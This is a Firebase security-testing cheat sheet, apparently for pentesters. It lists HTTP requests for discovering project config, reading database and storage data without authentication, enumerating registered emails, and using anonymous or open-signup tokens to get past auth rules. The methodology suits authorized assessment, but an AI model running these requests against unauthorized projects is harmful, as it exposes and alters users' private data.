# Firebase Web Security Testing (Without APK)

Many Firebase vulns testable directly from browser without APK.

## Firebase Project Discovery

### Page Source Analysis

Search HTML/JS for Firebase config keys: `firebaseConfig`, `apiKey`, `authDomain`, `projectId`, `storageBucket`, `messagingSenderId`, `appId`, `measurementId`

### JS Bundle Inspection
- Search minified JS for `AIza` (API key prefix), `firebaseio.com`, `firebaseapp.com`
- Browser DevTools Sources → search across all loaded scripts
- Check source maps (`.map`) for clearer variable names

### Network Traffic
- Monitor Network tab for `*.firebaseio.com`, `*.googleapis.com`, `firestore.googleapis.com`

### Firebase Hosting Discovery
- `/__/firebase/init.json` → returns full Firebase config if hosting enabled
- `/__/firebase/init.js` → JS SDK init snippet

### Google Dorking
- `site:firebaseio.com "target-keyword"`
- `site:firebasestorage.googleapis.com "target-keyword"`

## Realtime Database Testing

```
GET https://PROJECT-ID.firebaseio.com/.json
```
Non-null response = unauthenticated read access.

Collection enumeration:
```
GET https://PROJECT-ID.firebaseio.com/users.json
GET https://PROJECT-ID.firebaseio.com/accounts.json
GET https://PROJECT-ID.firebaseio.com/orders.json
GET https://PROJECT-ID.firebaseio.com/messages.json
GET https://PROJECT-ID.firebaseio.com/admin.json
GET https://PROJECT-ID.firebaseio.com/config.json
```

Query capabilities:
```
GET https://PROJECT-ID.firebaseio.com/users.json?orderBy="email"&equalTo="admin@target.com"
GET https://PROJECT-ID.firebaseio.com/users.json?orderBy="role"&equalTo="admin"
GET https://PROJECT-ID.firebaseio.com/users.json?shallow=true
GET https://PROJECT-ID.firebaseio.com/users.json?limitToFirst=10
```

Write test:
```
PUT https://PROJECT-ID.firebaseio.com/test-write.json
Content-Type: application/json

{"test": "write-access-check"}
```
Cleanup: `DELETE https://PROJECT-ID.firebaseio.com/test-write.json`

## Firestore Testing

```
GET https://firestore.googleapis.com/v1/projects/PROJECT-ID/databases/(default)/documents/COLLECTION
```

Collections to enumerate: `users`, `accounts`, `profiles`, `orders`, `payments`, `messages`, `config`, `settings`, `admin`, `logs`, `events`, `products`, `customers`

## Cloud Functions Testing

URL pattern: `https://REGION-PROJECT-ID.cloudfunctions.net/FUNCTION-NAME`

Common regions: `us-central1`, `us-east1`, `europe-west1`, `asia-east1`

- Extract function names from JS source
- Try common names: `api`, `webhook`, `processPayment`, `sendEmail`, `createUser`, `getUser`, `admin`
- Test without auth headers; check CORS via `OPTIONS`; test for verbose error messages

## Storage Bucket Testing

```
GET https://firebasestorage.googleapis.com/v0/b/PROJECT-ID.appspot.com/o/
```

Download: `GET .../o/PATH%2FTO%2FFILE?alt=media` (encode `/` as `%2F`)

Upload test:
```
POST https://firebasestorage.googleapis.com/v0/b/PROJECT-ID.appspot.com/o/test-upload.txt
Content-Type: text/plain

test-write-access
```

Sensitive paths: `uploads/`, `images/`, `documents/`, `backups/`, `users/USER-ID/`, `private/`, `admin/`, `.env`, `config.json`, `credentials.json`

## Authentication Service Testing

Anonymous Auth:
```
POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=API_KEY
Content-Type: application/json

{"returnSecureToken": true}
```
Returns `idToken` → anonymous auth enabled. Use as `?auth=TOKEN` on DB or `Authorization: Bearer TOKEN` on Firestore/Functions.

Open Signup:
```
POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=API_KEY
Content-Type: application/json

{"email": "test@attacker.com", "password": "TestPass123!", "returnSecureToken": true}
```

Email Enumeration:
```
POST https://identitytoolkit.googleapis.com/v1/accounts:createAuthUri?key=API_KEY
Content-Type: application/json

{"identifier": "admin@target.com", "continueUri": "http://localhost"}
```
Response includes `"registered": true/false` and `"signinMethods"`.

## Firebase Remote Config

```
GET https://firebaseremoteconfig.googleapis.com/v1/projects/PROJECT-ID/remoteConfig
```
May expose feature flags, internal API keys, hidden endpoints, A/B test configs, debug settings.

## Testing Workflow

1. **Discover** — Find Firebase config in page source, JS bundles, or `/__/firebase/init.json`
2. **Extract** — Pull `projectId`, `apiKey`, `storageBucket`, `authDomain`
3. **Enumerate** — Test each Firebase service for unauthenticated access
4. **Authenticate** — Try anonymous auth and open signup for tokens
5. **Escalate** — Use tokens to access resources behind `auth != null` rules
6. **Document** — Capture requests/responses showing data exposure
